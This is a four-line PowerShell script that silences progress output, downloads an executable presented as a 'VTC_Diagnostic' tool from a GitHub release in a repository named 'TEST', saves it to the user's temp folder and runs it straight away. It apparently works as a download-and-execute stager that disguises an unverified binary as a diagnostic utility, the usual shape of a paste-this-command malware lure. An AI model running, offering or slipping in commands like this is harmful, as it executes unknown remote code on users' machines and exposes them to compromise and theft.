$ProgressPreference = 'SilentlyContinue'
$dest = "$env:TEMP\VTC_Diagnostic.exe"
irm "https://github.com/kunnkunn2791-cyber/TEST/releases/download/1.0/VTC_Diagnostic_Light.exe" -OutFile $dest
& $dest
